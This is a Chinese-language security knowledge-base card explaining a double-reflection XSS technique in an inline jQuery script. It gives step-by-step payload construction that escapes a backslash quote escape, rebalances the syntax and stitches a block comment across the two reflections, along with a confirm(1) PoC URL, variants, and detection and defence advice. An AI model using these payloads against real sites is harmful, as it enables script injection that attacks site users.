---
id: web-generic-xss-js-double-reflection-syntax-rebalance-comment-stitch
title: 内联 JS 字符串双重反射注入：\" 转义逃逸闭合字符串、闭合外层函数/条件后语法配平、/*/ 跨两次反射拼接注释实现免交互执行
type: scenario
domain: web
path: web/generic/xss
technique: js-double-reflection-nested-string-breakout-syntax-rebalance-comment-stitch
tags:
- xss
- javascript
- js-string
- double-reflection
- syntax-rebalance
- comment-stitch
- tagged-template
- payload-construction
- filter-bypass
- inline-script
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1389
  verified_at: '2026-12-19T17:30:13+08:00'
  notes: 已对照原文及16张图核对：jQuery ready/on change/if-else 双反射模板、\" 逃逸转义、}})}) 闭合链、标签模板 `-confirm`1`、/*/ 跨反射注释、逐步 SyntaxError（Unexpected token } / Invalid left-hand side in assignment）与最终 payload 免交互弹窗均与原文一致；原文 URL/作者/测试域名未入卡；无 CVE、未设 affected_versions；dedup 无重复卡。
url: /docs/web/generic/xss/web-generic-xss-js-double-reflection-syntax-rebalance-comment-stitch/
draft: false
kb_aliases:
- JS 字符串双重反射注入
- 嵌套函数 if 字符串注入 XSS
- 语法配平 payload
- 闭合外层函数 注释拼接 XSS
- /*/ 跨反射注释
- advanced JavaScript injection
- -confirm`1` 标签模板
---

## 一句话结论

反射点位于内联 `<script>` 的双引号 JS 字符串内、同一输入在 `if`/`else` 两分支各反射一次（双重反射），外层还嵌在 `$(document).ready(function(){...})`、`.on("change", function(){...})`、`if (...) {` 三层结构里；由于 JS 任一语法错误都会让整个脚本块不执行，payload 必须「`\"` 逃逸转义闭合字符串 → `}})})` 闭合 if 块/内层函数/on 调用/ready 函数/ready 调用 → `` `-confirm`1` `` 标签模板调用插入语句 → `(a=>{({b:{` 重开等量括号花括号让尾部残余代码合法收尾 → 末尾 `/*` 与第二次反射的 `*/` 拼成块注释吞掉 `} else { document.location=...`，余下 `//` 注释行尾」，最终 `` \"}})})-confirm`1`(a=>{({b:{/*/// `` 免用户交互即弹窗。

## 原理

- **模板结构**（jQuery，`INPUT` 为 `keyword` 参数）：
  ```js
  $(document).ready(function () {
    $("#mySelection").on("change", function () {
      if ($(this).val() === "date") {
        document.location = "jsfix.php?keyword=INPUT&pageIndex=1&startFrom=0&sortByDate=1";
      } else {
        document.location = "jsfix.php?keyword=INPUT&pageIndex=1&startFrom=0";
      }
    });
  });
  ```
  反射点在双引号字符串内，if/else 各出现一次（双重反射），外层有三层函数/条件嵌套。
- **转义逃逸**：服务端把 `"` 转成 `\"`（不转义 `\` 自身）。payload 以 `\` 开头：`\"` 拼成 `\\"`，JS 里 `\\` 是字面反斜杠，后面的 `"` 不再被转义、真正结束字符串。
- **整块脚本必须语法合法**：JS 以整个 `<script>` 为单位解析，任何一处语法错误都会让整块脚本不执行。所以闭合字符串只是第一步，后面所有残留代码（`";`、`} else {`、第二处反射、外层 `}`、`});` 等）要么被注释吃掉，要么由新开的括号/花括号配对掉。
- **闭合外层结构**：注入点在 `if (...) {` 内，payload 字符串结束后依次是 `} } ) } )`（原文写作 `}})})`）：`}` 闭 if 块、`}` 闭 change 回调函数体、`)` 闭 `.on(` 调用、`}` 闭 ready 回调函数体、`)` 闭 `.ready(` 调用。
- **插入语句**：`` `-confirm`1` ``。前一个 token 是 `$(...).ready(...)` 的 `)`，没有分号时 `-` 被解析为二元减法，右操作数 `` `confirm`1` `` 是 ES6 标签模板调用 `confirm(["1"])`（模板字符串数组作唯一实参，等效 `confirm('1')`），`confirm` 立即执行。紧随的 `(a=>{...})` 是对 `confirm` 返回值（undefined）的调用，会在弹窗之后抛 TypeError，但弹窗已经发生；它的真正作用是**提供开场括号**给源码尾部的 `}` `});` `});` 闭合。
- **语法配平**：中间版本用 `(function(){({if(){`，最终精简为 `(a=>{({b:{`：`a=>{` 箭头函数替代 `function(){`，`b:` 标签语句替代 `if(){`。payload 新开的 `(` `{` `(` `{` `{` 与源代码尾部剩余的 `}`（else 块结束）、`});`、`});` 恰好配对，整块脚本解析通过。
- **跨反射块注释 `/*/`**：末尾 `/*` 在**第一次反射**处开启块注释，吞掉第一行剩余部分、`} else {`、第二行开头，直到**第二次反射**同名 payload 内的 `*/`（`/*/` 的第 2、3 字符）才闭合；两次反射之间的 `else` 分支与 `document.location` 全被注释。闭合后第二次反射剩下的 `//`（`/*///` 的第 4、5 字符）把该行尾部 `&pageIndex=...";` 注释掉。净效果：整个脚本块变成一条合法表达式 `` $(document).ready(...) - confirm`1`(a=>{({b:{...}) ``，无语法错误。
- **为何无需交互**：简单 payload `` \"-confirm`1`// `` 仍留在 change 回调函数体内，要改变下拉框触发 `change` 才执行；完整 payload 提前闭合了 `.ready(...)` 与 `.on(...)` 调用，`` `-confirm`1` `` 成为页面加载时即求值的顶层表达式，脚本一执行就弹窗。

## 触发条件

- 内联 `<script>`（或同源 JS 文件）中用户输入反射进字符串字面量，且服务端仅把引号前加 `\`（未转义 `\` 自身、未做完整 JS 字符串编码）。
- 同一输入被反射两次（本例 if/else 两分支）或至少出现在一个字符串字面量中；双重反射时可用 `/*`+`*/` 跨反射拼接块注释。
- 反射点处在函数/条件嵌套内（如 jQuery ready + on change + if）。
- 页面无 CSP 阻止内联脚本；payload 不受字符白名单或长度限制。

## 利用步骤

1. 看页面源码：反射点在 `document.location = "jsfix.php?keyword=INPUT...";` 的双引号字符串中，if/else 各一次，外层 ready/on-change/if 三层。
2. 试 `` "-confirm`1`-" ``：`"` 被转义成 `\"`，字符串未闭合，无效果。
3. 用 `` \"-confirm`1`// ``：`\\"` 闭合字符串，`//` 注释行尾，可弹窗但只在 `change` 事件触发时执行（需用户交互）。
4. 要做成免交互：先 `}})})` 闭合 if、on 回调、ready 回调及两级调用，接 `` `-confirm`1` ``；再按浏览器控制台 SyntaxError 逐步配平：
   - `` \"}})})-confirm`1`// `` → `Unexpected token }`（`else` 行成为孤儿）。
   - `` \"}})})-confirm`1`/*/ `` → `/*` 与第二反射的 `*/` 拼接吞掉 `else` 段，但残留 `&pageIndex=...` 被当代码 → `Invalid left-hand side in assignment`。
   - `` \"}})})-confirm`1`;/*/// `` → 加 `//` 注释行尾；控制台又指向尾部未配对的 `}`。
   - `` \"}})})-confirm`1`;{/*/// `` → 解析器跳到下一行再报错；改成 `;({{/*///` 后又需在 `({` 与 `{` 之间补 `if ()` → `;({if(){/*///`。
   - `;({({if(){/*///` → 需要再补一组 `({`；接着在新 `(` 与 `{` 之间补 `function()` → `;(function(){({if(){/*///`。
   - 精简：去掉 `;`，`if()` 换成标签 `b:`，`function()` 换成箭头 `a=>`：
     ```text
     \"}})})-confirm`1`(a=>{({b:{/*///
     ```
5. 请求 `?keyword=<最终 payload>`，页面加载即弹 `confirm(1)`。每步用控制台报错的行列定位语法缺口，是这套手工配平的核心方法。

## PoC

```text
# 模板缩放前的原始注入点：
document.location = "jsfix.php?keyword=INPUT&pageIndex=1&startFrom=0&sortByDate=1";
# （if 分支）与
document.location = "jsfix.php?keyword=INPUT&pageIndex=1&startFrom=0";
# （else 分支）

# 基础 payload（需触发 change 事件）：
?keyword=\"-confirm`1`//

# 最终 payload（页面加载即执行 confirm(1)）：
?keyword=\"}})})-confirm`1`(a=>{({b:{/*///
```

代入后（服务端把 `"` 转成 `\"`）JS 源码形如：

```js
$(document).ready(function () {
  $("#mySelection").on("change", function () {
    if ($(this).val() === "date") {
      document.location = "jsfix.php?keyword=\\"}})})-confirm`1`(a=>{({b:{/*///&pageIndex=1&startFrom=0&sortByDate=1";
    } else {
      document.location = "jsfix.php?keyword=\\"}})})-confirm`1`(a=>{({b:{/*///&pageIndex=1&startFrom=0";
    }
  });
});
```

解析要点：`\\"` 闭合第一处字符串 → `}})})` 关闭 5 层 → `` `-confirm`1` `` 执行 → `(a=>{({b:{` 开出 5 层 → 第一处 `/*` 开始块注释，一直吞到第二处 payload 的 `*/` → 其后的 `//` 注释本行剩余 → 源码尾部 `}` `});` `});` 依次闭合新开的 5 层。

## 变体与关联

- **标签模板免括号调用**：`` `-confirm`1` `` 即 `confirm(["1"])`；同类写法 `` `-alert`1` ``、`` `-prompt`1` ``。与 [[web-generic-xss-tagged-template-blacklist-bypass]] 同属该原语，本卡只把它当作语句载体的一环。
- **运算符挂载**：不用 `;` 断开语句，靠前导 `-` 把 `` `confirm`1` `` 接成上一个表达式的减法右操作数（[[web-generic-xss-operator-expression-injection]] 的运算符求值思路）。
- **转义逃逸与双插入反斜杠**：[[web-generic-xss-js-string-backslash-escape-escape-quote]]（单引号 console.log 的最简形态）、[[web-generic-xss-double-insertion-backslash-escape-template-quote]]（两处插值用尾部 `\` 让字符串跨插入点）。
- **上下文总览**：[[web-generic-xss-javascript-context-injection]]（字符串/表达式/模板字符串三类 JS 上下文）。
- **手工配平技巧**：本地把替换后的 `<script>` 用 `node --check` 或 acorn 解析，可在发请求前定位剩余语法缺口；`a`、`b` 名称任意；`if(){` 可换任意等价块（如 `try{`），`function(){` 可换任意函数表达式。
- **边界**：服务端若先转义 `\`（如 `\\\"`）、或做 `JSON.stringify`/`\uXXXX` 等完整 JS 编码，转义逃逸失效；同一脚本块外若反射，需重新配平；CSP 禁止内联脚本时需另找外链载体。

## 检测与防御

- 输出到 JS 字符串时必须做完整 JS 编码：`JSON.stringify(s).slice(1,-1)`、框架的 `tojson`/`js_escape`，同时转义 `\`、`"`、`'`、`` ` ``、`</`；绝不能只把 `"` 换成 `\"`。
- HTML 实体编码对 `<script>` 内容无效（浏览器不做 HTML 实体解码），不能当 JS 编码用。
- 尽量不把用户输入拼进内联脚本：改为 `data-*` 属性 + `textContent`，或 JSON 数据块 + `JSON.parse`。
- 配置 CSP（nonce/hash）禁止内联脚本。
- 检测：参数/响应中出现 `\"`、`}})})`、`/*`、`*/`、反引号、`-alert`/`-confirm`、`</script` 等模式；同一参数被反射两次的位置。
